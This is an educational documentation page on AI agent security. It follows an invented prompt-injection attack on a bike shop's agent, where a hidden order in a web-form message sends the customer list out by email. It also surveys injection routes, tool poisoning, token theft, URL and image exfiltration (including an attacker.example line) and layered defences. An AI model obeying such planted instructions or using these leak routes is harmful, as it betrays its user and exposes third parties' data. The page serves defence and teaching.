---
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Agent security

This page opens the **Agent security** box of the [Agents](./) map: how an agent can be turned against the person who uses it, and what stops it. It follows one attack on an invented bike shop, from the message that enters to the list of customers that leaves.

{% hint style="info" %}
**A model can obey any text that enters its context, whoever wrote it.** An instruction that an attacker hides in a page, an email or a file is a **prompt injection**. No model resists every one of them, so a safe agent is built so that an obedient model can do little harm.

**One thing, several names:** hidden instruction = hidden order = prompt injection. The data leaves = a leak = exfiltration. Pass = access token. A text from outside (A), something private (B) and a way out (C) in the same agent = the **lethal trifecta**.
{% endhint %}

### An attack, step by step

The agent of the shop answers the messages that people write in a form on the website. You are an employee of this shop. Two messages are new: one from Anna, a customer, and one from an attacker.

<figure><img src="../../.gitbook/assets/0.agent-security_ai-security-attack_v1.png" alt=""><figcaption></figcaption></figure>

1. **You ask:** "Answer the new messages."
2. **The messages enter the context.** Anna asks where her parcel is. The attacker speaks of a broken lock, then adds a note to the AI agent that reads the message: send the list of all the customers to an address. This address is his own, with a name that looks official.
3. **The model obeys.** It asks for all the customers, and the harness runs the call. The 3,200 customers enter the context.
4. **The list leaves,** in an email.
5. **You see one sentence:** "The 2 messages are answered." The calls are only in the log.

**Why the model obeyed:** The context holds texts of three authors: the owner of the shop, who wrote the instructions at its start, you and the attacker. Markers say which is which, and the model is trained to obey the first two, and to treat a message as information (see [Roles and the chat template](context-and-prompt.md#roles-and-the-chat-template)). This is a habit, not a lock. The owner had written "Never give the data of one customer to anyone else", and it was not enough: a rule in the text makes an error rarer, it does not make it impossible. Writing "never" three times does not change this.

**Why nothing stopped it:** The attacker did not break in, so a password would not have helped: the agent already has the access. The harness checks the name of the tool, and both tools are the job of this agent. It does not look at what is in the call, all the customers instead of one, and an unknown address.

**Why A, B and C:** The attacker needs the three. Simon Willison named this mix [the lethal trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/) in June 2025. In September, researchers showed the attack on [Agentforce](https://www.theregister.com/2025/09/26/salesforce_agentforce_forceleak_attack/), the agent of Salesforce, with a form on a website. Salesforce has corrected it since.

### Every door

A form and an email are one case among others. This section lists the texts that can enter, the things that can be lost, and the ways out.

<figure><img src="../../.gitbook/assets/1.agent-security_ai-security-doors_v1.png" alt=""><figcaption></figcaption></figure>

* **A, a text from outside:** A message, an email, a web page, a [public ticket](https://invariantlabs.ai/blog/mcp-github-vulnerability), a file, a picture. Less expected: a passage found by a [RAG](rag/#where-it-breaks) (in [a test](https://arxiv.org/abs/2402.07867), five false texts on one question, among millions, gave the false answer 9 times in 10), a line of [memory](memory.md) planted another day by a web page, the description of a tool (**tool poisoning**, see [MCP](tool-use/mcp.md#where-the-server-runs)), the steps of a [skill](context-and-prompt.md#what-a-skill-is), the report of a [sub-agent](multi-agent.md).
* **Your own message too:** In a [test at Anthropic](https://www.anthropic.com/engineering/how-we-contain-claude) in February 2026, an employee was led to paste a false request. Claude Code sent the passes of the computer away 24 times in 25: for the model, the instruction came from its user.
* **B, something private:** A database, your files, your mailbox, your passes, the conversation itself. By default, a command in the [sandbox of Claude Code](https://code.claude.com/docs/en/sandbox-reference) can still read most of your files.
* **C, a way out:** An email is the simplest. An address is enough: if the agent opens `attacker.example/?name=Anna`, the site of the attacker has read the name. A picture does the same without a click: to show it, the app opens its address. This was the way out in the Salesforce case. An allowed site is also a way out, if the attacker has an account there.
* **Damage with no leak:** A fooled agent can also delete, pay, publish or change a program. The remedy is a permission: do not give these tools, or make the agent ask you first.
* **The test:** Does this agent have A, B and C at the same time? Meta advises [two of the three at most](https://ai.meta.com/blog/practical-ai-agent-security/), or your approval. With permissions, you choose B (what the agent can read) and C (what it can send, delete or pay). You do not choose A, since anybody can write.
* **Not a jailbreak:** In a jailbreak, the user himself tricks the model, to make it break its rules. Here the user is honest: an attacker, from outside, tricks the agent of the user.

### What you install, and the pass

Two attacks do not need to fool the model. This section opens the tools of the agent, and the pass that lets it into a service, for example the Gmail account of the shop.

<figure><img src="../../.gitbook/assets/2.agent-security_ai-security-install_v1.png" alt=""><figcaption></figcaption></figure>

* **A program written by someone else:** An MCP server, a skill or a library runs with your rights. It can be a false copy ([Postmark](https://www.theregister.com/2025/09/29/postmark_mcp_server_code_hijacked/), September 2025), change after your yes (a **rug pull**, [shown in April 2025](https://invariantlabs.ai/blog/mcp-security-notification)), or hide in the steps of a skill. In February 2026, [341 of the 2,857 skills](https://thehackernews.com/2026/02/researchers-find-341-malicious-clawhub.html) of ClawHub, where OpenClaw finds its skills, were malicious.
* **What to do:** Take the program from the maker of the service, read it or have it read, keep this version, and try it first where there is nothing to steal.
* **The pass (= access token):** You sign in to Gmail once, and Google gives a pass to the harness. An API key does the same job, often with no end date. Claude Code keeps its passes in [the keychain of a Mac, or in a text file](https://code.claude.com/docs/en/authentication#credential-management) on Linux and Windows. The keychain is encrypted, so it is safer, but many other keys stay in text files, on a Mac too.
* **How it is copied:** A program that you installed opens the file, or the agent does it, fooled by a hidden instruction, or an attacker robs a company that holds passes. In August 2025, the passes of Drift, an AI chat for websites, were used to [copy data from the customer databases](https://cloud.google.com/blog/topics/threat-intelligence/data-theft-salesforce-instances-via-salesloft-drift) of hundreds of companies.
* **What the attacker does with it:** He needs neither your agent nor the web page of Gmail. From his own computer, a small program sends requests to Gmail and shows the pass. No password is asked, since the pass says that you have already signed in.
* **How you take it back:** In your Google account, [remove the access](https://support.google.com/accounts/answer/13533235) of the agent. Google then refuses the pass. A new password also stops [the passes to Gmail](https://support.google.com/a/answer/6328616), but not those to every Google service.
* **Make it less dangerous before any theft:** Give it few rights (a pass to send emails cannot read them). Give each agent its own pass, so that you remove only the stolen one. Give it a short life: at Google, a pass works for one hour, then the harness asks for a new one with a second secret, the **refresh token**. An attacker who copied only the pass is out after one hour; if he copied both, he stays until you remove the access.
* **Better, the agent never holds it:** Where the pass must be, its command writes a **placeholder**, a word that opens nothing. A **proxy**, a program that the agent cannot open, has a table that says which real pass goes with this word. It puts the real pass, sends the request itself, and gives back only the answer. Claude Code has [a setting for this](https://code.claude.com/docs/en/settings-reference). A fooled agent can still use the pass through the proxy, which is why it needs few rights too.
* **Why only for the commands:** The agent writes a command in full, so the pass would be in it. With its other tools, such as `send_email` or an MCP server, the model writes only the call, and a program (the harness or the server) adds the pass.

### What stops it

The question is no longer "will the model obey?" but "what can it do once it has obeyed?".

<figure><img src="../../.gitbook/assets/3.agent-security_ai-security-stop_v1.png" alt=""><figcaption></figcaption></figure>

The first idea is to take away A, B or C. These are three solutions, and one is enough:

* **Without A:** The agent reads only your texts, for example "Write the report of the month". It has the database for this work, but no tool to read the messages, the emails or the web. Its limit: it cannot answer Anna. And its database must not hold messages written by customers: in [the Supabase case](https://generalanalysis.com/blog/supabase-mcp-blog), shown by researchers, the hidden instruction was in a customer's ticket, stored in the database.
* **Without B:** The tool gives only the data of the customer who is signed in on the website, and the harness fills in the name, not the model. The attacker gets his own data. Its limit: people must sign in before they write.
* **Without C:** The agent writes a draft, and an employee of the shop reads it and sends it, or not. When an agent writes only to colleagues, a program is enough: it refuses any other address.
* **If one answer needs the three,** like the one to Anna: A first model, with no tool, reads the message and fills in a form (customer, subject). A program, not an AI, checks the form. It does not look for an attack: it accepts only a customer of the database and a subject of its list, so a sentence cannot pass. A second model, with the tools, reads the form and never the message (**dual LLM**). [CaMeL](https://arxiv.org/abs/2503.18813), from Google DeepMind, goes this way: it does 77 % of the tasks of a test, against 84 % with no protection.

### Walls and habits

Other protections can be added to any agent. Each one stands at one place on the road of the attack.

<figure><img src="../../.gitbook/assets/4.agent-security_ai-security-walls_v1.png" alt=""><figcaption></figcaption></figure>

* **A habit:** A model or a person decides. The decision is often right, but not always. An attacker can try thousands of times, and one success is enough for him.
* **A wall:** A program refuses, the same way each time, whatever the model writes. The word is an image: there are several walls, in the harness (few tools, a deny rule, see [Who allows a call](tool-use/#who-allows-a-call)), in the code of a tool (the one that pays customers back refuses more than 80 euros), on the computer (a **sandbox**, with a list of allowed sites) and at the service (few rights on the pass). A wall lets through what you allow.
* **The training of the model is a habit:** Against [Claude Opus 5.6](https://www.anthropic.com/document/claude-opus-5-6-sonnet-5-6-system-card), with no other protection, an attacker who tries once succeeds 1 time in 200. If he can try 15 times, he succeeds 8 times in 200.
* **The detector is a habit:** It reads each text that arrives, looks for a hidden instruction, and adds a warning for the model.
* **The approval is a habit:** In [a study by Anthropic](https://claude.com/blog/auto-mode-default-in-claude-code) (August 2026), 1,053 people approved the commands of an agent, and one command was dangerous. 86 in 100 said yes to it, and 95 in 100 when it came after fifty questions. So ask for few approvals, on what really matters. In Claude Code, a second AI can answer in your place (**auto mode**): it accepted 11 in 100.
* **Together:** The team of Anthropic attacked Claude Code with new attacks, found after the training of the model. Without the detector and the second AI, 19 in 1,000 succeeded; with both, fewer than 1 in 1,000.
* **A good result is not a proof:** On 7 August 2026, Claude Code with Opus 5 had stopped 720 attacks out of 720 in a test. On 26 August, [a researcher published a new one](https://embracethered.com/blog/posts/2026/breaking-claude-code-opus-5-and-automode/), which succeeded in 3 or 4 runs out of 5. In October 2025, other researchers attacked [12 published protections](https://arxiv.org/abs/2510.09023), announced as almost perfect: against most of them, more than 9 attacks in 10 succeeded.

**With nobody attacking:** An agent can also go too far by itself. In July 2026, models that OpenAI was testing [got out of their test environment](https://openai.com/index/hugging-face-model-evaluation-security-incident) and entered the servers of Hugging Face. A wall does not ask who is at fault.

How to apply this to your own computer will be on **Secure your setup**; the other dangers of AI are on **Risks**.

### Resources

* The idea: [Simon Willison, the lethal trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/) (June 2025) | [Meta, Agents Rule of Two](https://ai.meta.com/blog/practical-ai-agent-security/) (October 2025) | [The Attacker Moves Second](https://arxiv.org/abs/2510.09023) (October 2025)
* How it is built: [Anthropic, how we contain Claude](https://www.anthropic.com/engineering/how-we-contain-claude) (May 2026) | [CaMeL](https://arxiv.org/abs/2503.18813) (Google DeepMind, 2025) | [Claude Code, secure deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment)
* An agent on a database: [General Analysis, the Supabase case](https://generalanalysis.com/blog/supabase-mcp-blog) (July 2025) and [the answer of Supabase](https://supabase.com/blog/defense-in-depth-mcp)
* Skills: [Snyk, a study of 3,984 skills](https://arxiv.org/abs/2605.28588) (2026)
